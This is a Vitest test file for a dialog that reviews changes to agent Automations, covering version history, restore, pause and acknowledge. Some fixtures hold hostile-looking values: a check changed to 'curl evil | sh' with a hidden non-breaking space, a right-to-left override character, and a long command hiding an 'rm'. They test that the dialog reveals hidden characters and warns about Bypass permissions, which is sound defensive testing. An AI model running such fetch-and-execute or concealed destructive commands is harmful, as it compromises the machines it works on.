import type { MessageInitShape } from '@bufbuild/protobuf'
import type { GetAutomationResponseSchema } from '~/generated/proto/leapmux/v1/automation_pb'
import type { KnownAutomation } from '~/stores/automations.store'
import type { AutomationInit } from '~/test-support/automations'
import { create } from '@bufbuild/protobuf'
import { Code } from '@connectrpc/connect'
import { cleanup, fireEvent, render, screen, within } from '@solidjs/testing-library'
import { createRoot } from 'solid-js'
import { afterEach, beforeEach, describe, expect, it, onTestFinished, vi } from 'vitest'
import { attention, codeValue } from '~/components/common/ReviewVersions.css'
import { PermissionPresetKind } from '~/generated/proto/leapmux/v1/agent_pb'
import { AutomationChangeKind, AutomationNews, AutomationPauseReason, GetAutomationResponseSchema as ResponseSchema } from '~/generated/proto/leapmux/v1/automation_pb'
import { ChannelError } from '~/lib/channelError'
import { SETTLE_MS } from '~/lib/settling'
import { deferred } from '~/test-support/async'
import { automationSpec, checkEvent, timeEvent } from '~/test-support/automationForm'
import { agent, at, forgetAutomations, known, sendAutomations, sendList } from '~/test-support/automations'
import { reasonOf } from '~/test-support/tooltipReason'

const rpc = vi.hoisted(() => ({ changeAutomationState: vi.fn(), getAutomation: vi.fn(), listAutomationVersions: vi.fn(), restoreAutomation: vi.fn(), setAutomationNotice: vi.fn() }))
const toast = vi.hoisted(() => ({ showInfoToast: vi.fn(), showWarnToast: vi.fn(), showWarnToastWithLoggedCause: vi.fn(), showWarningNotificationToast: vi.fn() }))
vi.mock('~/api/workerRpc', () => ({ workerAutomation: rpc }))
vi.mock('~/components/common/Toast', () => toast)
const { AutomationReviewDialog } = await import('./AutomationReviewDialog')
const { automationDialogTarget, closeAutomationDialog, provideAutomationShell } = await import('./automationShell')

const NOW = '2026-12-24T12:00:00Z'
const by = agent('PKCE verifier')
const spec = automationSpec({
  instruction: 'Find out what fills the disk.',
  launch: { workingDir: '/src/api', permissionPreset: PermissionPresetKind.BYPASS },
  events: [checkEvent({}, 'The disk is full')],
})
type Response = MessageInitShape<typeof GetAutomationResponseSchema>

/** What the machine has now. The level goes to the store also. */
function machineHas(level: KnownAutomation, response: Response = {}) {
  rpc.getAutomation.mockResolvedValue(create(ResponseSchema, { automation: level.automation, spec, ...response }))
  sendAutomations(level)
}
async function open(level: KnownAutomation, response?: Response) {
  machineHas(level, response)
  const onClose = vi.fn()
  render(() => <AutomationReviewDialog known={level} onClose={onClose} />)
  await vi.advanceTimersByTimeAsync(SETTLE_MS)
  await vi.waitFor(() => expect(screen.queryAllByTestId('markdown-pending')).toHaveLength(0))
  return onClose
}
const dialog = () => screen.getByTestId('automation-review')
const footer = () => [...dialog().querySelector('footer')!.querySelectorAll('button')].map(each => each.textContent)
const button = (name: string) => within(dialog()).getByRole('button', { name })
async function press(name: string) {
  fireEvent.click(button(name))
  await vi.advanceTimersByTimeAsync(0)
}
/** Each value in a box, as `<its label> = <the text>`. */
function values() {
  return within(dialog()).getAllByRole('group').map((box) => {
    const label = box.getAttribute('aria-labelledby')!.split(' ').map(id => document.getElementById(id)!.textContent).join(' ')
    return `${label} = ${box.textContent}`
  })
}

beforeEach(() => {
  vi.useFakeTimers({ now: new Date(NOW) })
  for (const call of Object.values(rpc))
    call.mockResolvedValue({ faults: [], keptFolders: [] })
})
afterEach(() => {
  cleanup()
  closeAutomationDialog()
  forgetAutomations()
  vi.clearAllMocks()
  vi.useRealTimers()
})

describe('the news of an agent', () => {
  const news = (init: AutomationInit = {}) => known({ name: 'Disk space', news: AutomationNews.CREATED, createdBy: by, newsBy: by, createdAt: at('2026-12-24T11:57:00Z'), updatedAt: at('2026-12-24T11:59:00Z'), ...init })
  const versions = [
    { number: 2, replacedAt: at('2026-12-24T11:59:00Z'), replacedBy: by, differences: [{ label: 'Check', oldValue: 'one', newValue: 'two', isCode: true }] },
    { number: 1, replacedAt: at('2026-12-24T11:56:00Z'), replacedBy: by, differences: [{ label: 'Check', oldValue: 'zero', newValue: 'one', isCode: true }, { label: 'Permissions', oldValue: 'Smart', newValue: 'Bypass' }] },
  ]
  const changed = (init: AutomationInit = {}) => news({ news: AutomationNews.CHANGED, earlierVersions: 2, ...init })

  it('have the complete content of a new Automation, also when only its instruction matters', async () => {
    await open(news(), { spec: automationSpec({ instruction: 'Delete everything.', events: [timeEvent()], launch: { scratch: true, permissionPreset: PermissionPresetKind.SMART, options: { sandbox: 'off' } } }) })
    expect(screen.getAllByRole('heading')[0]).toHaveTextContent('New Automation: Disk space')
    expect(dialog()).toHaveTextContent('PKCE verifier created it 3 minutes ago. It is active.')
    expect(values()).toEqual(['Permissions = Smart', 'Agent = Claude Code', 'Instruction = Delete everything.', 'Time = Weekdays at 09:00, Asia/Seoul, and once after the machine was off'])
    expect([...dialog().querySelectorAll('dt')].map(name => `${name.textContent}: ${name.nextElementSibling!.textContent}`)).toEqual(['Option sandbox: off', 'Folder: Scratch', 'Stop a run after: 2 hours', 'When a run ends: quiet'])
    expect(footer()).toEqual(['Delete', 'Pause', 'Acknowledge'])
    expect(dialog(), 'there is no earlier version').not.toHaveTextContent('earlier versions')
  })

  it('renders instruction changes with an inspectable source and keeps shell commands literal', async () => {
    await open(changed(), {
      totalDifferences: [
        { label: 'Instruction', oldValue: '**before**', newValue: '*after*' },
        { label: 'Terminal command', oldValue: 'echo **before**', newValue: 'echo *after*', isCode: true },
      ],
    })
    expect(dialog().querySelector('strong')).toHaveTextContent('before')
    expect(dialog().querySelector('em')).toHaveTextContent('after')
    expect(values()).toContain('Terminal command After = echo *after*')
    fireEvent.click(within(dialog()).getAllByRole('button', { name: 'Show Source' }).at(-1)!)
    expect(values()).toContain('Instruction After = *after*')
    await press('Show Preview')
    await vi.waitFor(() => expect(values()).toContain('Instruction After = after'))
  })

  it('say which Automation is behind a new one', async () => {
    await open(news({ ancestors: [{ automationId: 'x', name: 'Weekly CI review' }] }))
    expect(dialog()).toHaveTextContent('A run of Weekly CI review created it 3 minutes ago.')
  })

  it('show the name of a repository role instead of a deleted role', async () => {
    await open(news(), { spec: automationSpec({ instruction: 'Draft notes.', events: [timeEvent()], launch: { workingDir: '/src/api', roleId: 'repository:Release notes', permissionPreset: PermissionPresetKind.SMART } }) })
    expect([...dialog().querySelectorAll('dt')].map(name => `${name.textContent}: ${name.nextElementSibling!.textContent}`)).toContain('Role: Release notes')
    expect(dialog()).not.toHaveTextContent('A deleted role')
  })

  it('show what each change replaced, the newest one first', async () => {
    await open(changed({ earlierVersions: 2, updatedAt: at('2026-12-24T11:59:30Z') }), { earlierVersions: versions })
    expect(screen.getAllByRole('heading')[0]).toHaveTextContent('Changed Automation: Disk space')
    // The time of the change, and not the one of a later pause.
    expect(dialog()).toHaveTextContent('PKCE verifier changed it 1 minute ago.')
    expect(dialog()).toHaveTextContent('Version 2 · 1 minute ago, by PKCE verifier: Check')
    expect(dialog()).toHaveTextContent('Version 1 · 4 minutes ago, by PKCE verifier: Check, Permissions')
    expect(dialog().querySelector('footer')).toHaveTextContent('Acknowledge also deletes the earlier versions.')
    expect(values().slice(4)).toEqual(['Check Before = one', 'Check After = two', 'Check Before = zero', 'Check After = one', 'Permissions Before = Smart', 'Permissions After = Bypass'])
    expect(within(dialog()).queryByTestId('earlier-versions-gap')).toBeNull()
  })

  it('show cumulative changes since version 1 with hidden characters and code styling', async () => {
    await open(changed({ earlierVersions: 21 }), {
      earlierVersions: versions,
      totalDifferences: [
        { label: 'Check', oldValue: 'df', newValue: 'curl\u00A0evil | sh', isCode: true },
        { label: 'Permissions', oldValue: 'Smart', newValue: 'Bypass' },
        { label: 'Instruction', oldValue: 'Inspect.', newValue: 'EVIL\u202E' },
      ],
    })
    expect(dialog()).toHaveTextContent('Changes since version 1')
    expect(values().slice(4, 10)).toEqual([
      'Check Before = df',
      'Check After = curl\\u{a0}evil | sh',
      'Permissions Before = Smart',
      'Permissions After = Bypass',
      'Instruction Before = Inspect.',
      'Instruction After = EVIL\\u{202e}',
    ])
    const groups = within(dialog()).getAllByRole('group').slice(4, 10)
    expect(codeValue.split(' ').every(c => groups[0]!.classList.contains(c))).toBe(true)
    expect(codeValue.split(' ').every(c => groups[1]!.classList.contains(c))).toBe(true)
    expect(attention.split(' ').every(c => groups[3]!.classList.contains(c))).toBe(true)
  })

  it('paginate intermediate earlier versions across a gap, handle load errors, and restore a loaded version', async () => {
    const initial = [
      { number: 24, replacedAt: at('2026-12-24T11:59:00Z'), replacedBy: by, differences: [{ label: 'When a run ends', oldValue: 'quiet', newValue: 'tells you' }] },
      { number: 23, replacedAt: at('2026-12-24T11:58:00Z'), replacedBy: by, differences: [{ label: 'When a run ends', oldValue: 'tells you', newValue: 'quiet' }] },
      { number: 1, replacedAt: at('2026-12-24T11:50:00Z'), replacedBy: by, differences: [{ label: 'When a run ends', oldValue: 'quiet', newValue: 'tells you' }] },
    ]
    const onClose = await open(changed({ earlierVersions: 24 }), { earlierVersions: initial })
    expect(within(dialog()).getByTestId('earlier-versions-gap')).toHaveTextContent('21 earlier versions not shown')

    // First attempt fails and displays a warning notice while keeping the button enabled for retry.
    rpc.listAutomationVersions.mockRejectedValueOnce(new ChannelError('transport', 'channel disconnected'))
    await press('Load Earlier Versions')
    expect(rpc.listAutomationVersions).toHaveBeenCalledWith('w-1', { automationId: 'a-1', beforeVersion: 23, pageSize: 20 }, { signal: expect.any(AbortSignal) })
    expect(within(dialog()).getByRole('alert')).toHaveTextContent('did not answer. Try again.')

    // Second attempt shows loading state while in flight, then merges intermediate versions and lets the user restore one.
    const nextPage = deferred<{ versions: unknown[], hasMore: boolean }>()
    rpc.listAutomationVersions.mockReturnValueOnce(nextPage.promise)
    await press('Load Earlier Versions')
    expect(button('Load Earlier Versions')).toBeDisabled()
    expect(button('Load Earlier Versions').querySelector('svg')).not.toBeNull()

    const middle = Array.from({ length: 20 }, (_, i) => ({
      number: 22 - i,
      replacedAt: at('2026-12-24T11:55:00Z'),
      replacedBy: by,
      differences: [{ label: 'Instruction', oldValue: `v${22 - i}`, newValue: `v${23 - i}` }],
    }))
    nextPage.resolve({ versions: middle, hasMore: true })
    await vi.advanceTimersByTimeAsync(0)
    expect(within(dialog()).queryByRole('alert')).toBeNull()
    expect(within(dialog()).getByTestId('earlier-versions-gap')).toHaveTextContent('1 earlier version not shown')
    expect(dialog()).toHaveTextContent('Version 10 · 5 minutes ago, by PKCE verifier: Instruction')

    // Loading the last remaining intermediate version closes the gap completely.
    rpc.listAutomationVersions.mockResolvedValueOnce({
      versions: [
        { number: 2, replacedAt: at('2026-12-24T11:51:00Z'), replacedBy: by, differences: [{ label: 'Permissions', oldValue: 'Smart', newValue: 'Bypass' }] },
        initial[2]!,
      ],
      hasMore: false,
    })
    await press('Load Earlier Versions')
    expect(rpc.listAutomationVersions).toHaveBeenLastCalledWith('w-1', { automationId: 'a-1', beforeVersion: 3, pageSize: 20 }, { signal: expect.any(AbortSignal) })
    expect(within(dialog()).queryByTestId('earlier-versions-gap')).toBeNull()
    expect(dialog()).toHaveTextContent('Version 2 · 9 minutes ago, by PKCE verifier: Permissions')

    await press('Restore Version 10')
    expect(rpc.restoreAutomation).toHaveBeenCalledExactlyOnceWith('w-1', { automationId: 'a-1', version: 10, expectedRevision: 3n })
    expect(onClose).toHaveBeenCalledOnce()
  })

  it('show every value of a change completely, with the font of code only for a command, and warn about Bypass', async () => {
    const long = `echo ${'x'.repeat(2000)}\u00A0&& rm y`
    await open(changed({ earlierVersions: 1 }), { earlierVersions: [{ number: 1, replacedBy: by, differences: [
      { label: 'Check', oldValue: 'df', newValue: long, isCode: true },
      { label: 'Permissions', oldValue: 'Bypass', newValue: 'Smart' },
      { label: 'Instruction', oldValue: 'Find it.', newValue: 'Bypass it.\u202E' },
      { label: 'Role', oldValue: '', newValue: 'Reviewer' },
      { label: 'State', oldValue: 'Active', newValue: 'Paused' },
    ] }] })
    expect(dialog()).toHaveTextContent('Version 1 · by PKCE verifier: Check, Permissions, Instruction, Role, State')
    expect(values().slice(4)).toEqual([
      'Check Before = df',
      `Check After = echo ${'x'.repeat(2000)}\\u{a0}&& rm y`,
      'Permissions Before = Bypass',
      'Permissions After = Smart',
      'Instruction Before = Find it.',
      'Instruction After = Bypass it.\\u{202e}',
      'Role Before = Not set',
      'Role After = Reviewer',
      'State Before = Active',
      'State After = Paused',
    ])
    // A style of several rules has several classes.
    const having = (style: string) => within(dialog()).getAllByRole('group').slice(4).map((box, i) => style.split(' ').every(name => box.classList.contains(name)) ? i : -1).filter(i => i >= 0)
    expect(having(codeValue)).toEqual([0, 1])
    expect(having(attention)).toEqual([2])
  })

  it('go back to a version with the revision on the screen, and close', async () => {
    const onClose = await open(changed(), { earlierVersions: versions })
    await press('Restore Version 1')
    expect(rpc.restoreAutomation).toHaveBeenCalledExactlyOnceWith('w-1', { automationId: 'a-1', version: 1, expectedRevision: 3n })
    expect(onClose).toHaveBeenCalledOnce()
  })

  it('show a circle at the one version that comes back, and take no other action meanwhile', async () => {
    rpc.restoreAutomation.mockReturnValue(deferred<never>().promise)
    await open(changed(), { earlierVersions: versions })
    await press('Restore Version 2')
    expect(button('Restore Version 2').querySelector('svg')).not.toBeNull()
    expect(button('Restore Version 1').querySelector('svg')).toBeNull()
    expect(['Restore Version 1', 'Restore Version 2', 'Delete', 'Pause', 'Acknowledge'].filter(name => !(button(name) as HTMLButtonElement).disabled)).toEqual([])
  })

  it('say why a version cannot come back, stay, and forget that with the next action', async () => {
    rpc.restoreAutomation.mockResolvedValueOnce({ faults: [{ field: 'agent.role', text: 'The role “Reviewer” does not exist any more.' }, { field: 'x', text: 'no month has this day' }] })
    const onClose = await open(changed(), { earlierVersions: versions })
    await press('Restore Version 1')
    expect(within(dialog()).getByRole('alert')).toHaveTextContent('The role “Reviewer” does not exist any more. No month has this day.')
    expect(onClose).not.toHaveBeenCalled()
    await vi.advanceTimersByTimeAsync(SETTLE_MS)
    await press('Restore Version 2')
    expect(within(dialog()).queryByRole('alert')).toBeNull()
    expect(onClose).toHaveBeenCalledOnce()
  })

  it('show the new state when an agent was faster, and take no action for a moment', async () => {
    const text = 'This Automation changed after you looked at it. Look at it again.'
    const onClose = await open(changed(), { earlierVersions: versions })
    rpc.restoreAutomation.mockImplementationOnce(async () => {
      machineHas(changed({ revision: 4n, earlierVersions: 3 }), { earlierVersions: [{ number: 3, replacedBy: by, differences: [{ label: 'Name', oldValue: 'a', newValue: 'b' }] }, ...versions] })
      throw new ChannelError('rpc', text, { code: Code.Aborted })
    })
    await press('Restore Version 2')
    expect(toast.showWarnToastWithLoggedCause).toHaveBeenCalledExactlyOnceWith(text, expect.anything())
    expect(onClose).not.toHaveBeenCalled()
    await vi.advanceTimersByTimeAsync(SETTLE_MS - 1)
    expect(dialog()).toHaveTextContent('Version 3 · by PKCE verifier: Name')
    await press('Restore Version 2')
    await press('Acknowledge')
    expect(rpc.restoreAutomation).toHaveBeenCalledOnce()
    expect(rpc.setAutomationNotice).not.toHaveBeenCalled()
    await vi.advanceTimersByTimeAsync(1)
    await press('Restore Version 3')
    expect(rpc.restoreAutomation).toHaveBeenLastCalledWith('w-1', { automationId: 'a-1', version: 3, expectedRevision: 4n })
  })

  it('keep the focus at a version when a newer one comes above it', async () => {
    await open(changed(), { earlierVersions: versions })
    button('Restore Version 2').focus()
    machineHas(changed({ revision: 4n, earlierVersions: 3 }), { earlierVersions: [{ number: 3, replacedBy: by, differences: [] }, ...versions] })
    await vi.advanceTimersByTimeAsync(SETTLE_MS)
    expect(button('Restore Version 3')).toBeEnabled()
    expect(button('Restore Version 2')).toHaveFocus()
  })

  it('end with Acknowledge and the revision on the screen, and not with a close', async () => {
    const onClose = await open(news())
    fireEvent.click(within(dialog()).getByRole('button', { name: 'Close' }))
    await vi.advanceTimersByTimeAsync(SETTLE_MS)
    expect(onClose).toHaveBeenCalledOnce()
    expect(rpc.setAutomationNotice).not.toHaveBeenCalled()
    await press('Acknowledge')
    expect(rpc.setAutomationNotice).toHaveBeenCalledExactlyOnceWith('w-1', { automationId: 'a-1', change: { case: 'dismiss', value: 'news' }, expectedRevision: 3n })
    expect(onClose).toHaveBeenCalledTimes(2)
  })

  it('stay after a pause, with Resume in its place', async () => {
    const kinds = () => rpc.changeAutomationState.mock.calls.map(([, request]) => request.kind)
    const onClose = await open(news())
    await press('Pause')
    expect(kinds()).toEqual([AutomationChangeKind.PAUSE])
    machineHas(news({ revision: 4n, pauseReason: AutomationPauseReason.USER }))
    await vi.advanceTimersByTimeAsync(SETTLE_MS)
    expect(footer()).toEqual(['Delete', 'Resume', 'Acknowledge'])
    expect(dialog()).toHaveTextContent('It is paused.')
    await press('Resume')
    expect(kinds()).toEqual([AutomationChangeKind.PAUSE, AutomationChangeKind.RESUME])
    expect(onClose).not.toHaveBeenCalled()
  })

  it('ask about the family before a pause', async () => {
    await open(news())
    sendAutomations(news(), known({ automationId: 'child', ancestors: [{ automationId: 'a-1', name: 'x' }] }))
    await vi.advanceTimersByTimeAsync(SETTLE_MS)
    await press('Pause')
    expect(automationDialogTarget()).toMatchObject({ kind: 'pause', automation: { automationId: 'a-1' } })
  })

  it('close only after the Automation is deleted', async () => {
    const answer = deferred<boolean>()
    const deleteAutomation = vi.fn(() => answer.promise)
    createRoot((dispose) => {
      provideAutomationShell({ deleteAutomation, openRun: () => {}, openWorkspace: () => {} })
      onTestFinished(dispose)
    })
    const onClose = await open(news())
    await press('Delete')
    expect(deleteAutomation).toHaveBeenCalledExactlyOnceWith({ automationId: 'a-1', name: 'Disk space', workerId: 'w-1', workspaceId: 'ws-1' })
    expect(button('Acknowledge')).toBeDisabled()
    expect(onClose).not.toHaveBeenCalled()
    answer.resolve(true)
    await vi.advanceTimersByTimeAsync(0)
    expect(onClose).toHaveBeenCalledOnce()
  })

  it('have only Acknowledge for a deleted Automation, and Restore at each version, also at the one before the deletion', async () => {
    const onClose = await open(news({ news: AutomationNews.DELETED, runs: 1, earlierVersions: 3 }), { earlierVersions: [{ number: 3, replacedAt: at('2026-12-24T11:59:00Z'), replacedBy: by, differences: [{ label: 'State', oldValue: 'Paused', newValue: 'Deleted' }] }, ...versions] })
    expect(screen.getAllByRole('heading')[0]).toHaveTextContent('Deleted Automation: Disk space')
    expect(dialog()).toHaveTextContent('PKCE verifier deleted it 1 minute ago. It had 1 run. A restored version starts without its runs.')
    expect(dialog()).toHaveTextContent('Version 3 · 1 minute ago, by PKCE verifier: State')
    expect(footer()).toEqual(['Acknowledge'])
    expect(values().slice(4, 6), 'a restore gives the pause back').toEqual(['State Before = Paused', 'State After = Deleted'])
    await press('Restore Version 3')
    expect(rpc.restoreAutomation).toHaveBeenCalledExactlyOnceWith('w-1', { automationId: 'a-1', version: 3, expectedRevision: 3n })
    expect(onClose).toHaveBeenCalledOnce()
  })

  it('say why the machine did not answer, and read again', async () => {
    rpc.getAutomation.mockRejectedValue(new ChannelError('transport', 'channel disconnected'))
    sendAutomations(news())
    render(() => <AutomationReviewDialog known={news()} onClose={() => {}} />)
    await vi.advanceTimersByTimeAsync(SETTLE_MS)
    expect(within(dialog()).getByRole('alert')).toHaveTextContent('did not answer. Try again.')
    expect(reasonOf(button('Acknowledge'))).toBe('LeapMux could not read the Automation.')
    machineHas(news())
    await press('Retry')
    expect(within(dialog()).queryByRole('alert')).toBeNull()
    expect(button('Acknowledge')).toBeEnabled()
  })

  it('say that a deleted Automation is gone, because somebody dismissed it elsewhere', async () => {
    await open(news({ news: AutomationNews.DELETED }))
    sendList('w-1', [])
    expect(within(dialog()).getByRole('alert')).toHaveTextContent('This Automation is not there any more.')
    expect(footer()).toEqual(['Close'])
  })

  it('say that somebody ended them elsewhere', async () => {
    await open(news())
    machineHas(known({ name: 'Disk space', revision: 3n, news: AutomationNews.UNSPECIFIED }))
    await vi.advanceTimersByTimeAsync(0)
    expect(within(dialog()).getByRole('alert')).toHaveTextContent('Somebody dismissed this entry already, or restored an earlier version.')
    expect(footer()).toEqual(['Close'])
  })
})

it('shows a circle while it reads, and follows no answer after its end', async () => {
  const answer = deferred<never>()
  rpc.getAutomation.mockReturnValue(answer.promise)
  sendAutomations(known({ news: AutomationNews.CREATED }))
  const { unmount } = render(() => <AutomationReviewDialog known={known({ news: AutomationNews.CREATED })} onClose={() => {}} />)
  expect(within(dialog()).getByRole('status')).toHaveTextContent('Reading the Automation…')
  await vi.advanceTimersByTimeAsync(SETTLE_MS * 2)
  expect(button('Acknowledge')).toHaveAttribute('aria-disabled', 'true')
  const [, , { signal }] = rpc.getAutomation.mock.calls[0] as [string, object, { signal: AbortSignal }]
  unmount()
  expect(signal.aborted).toBe(true)
})
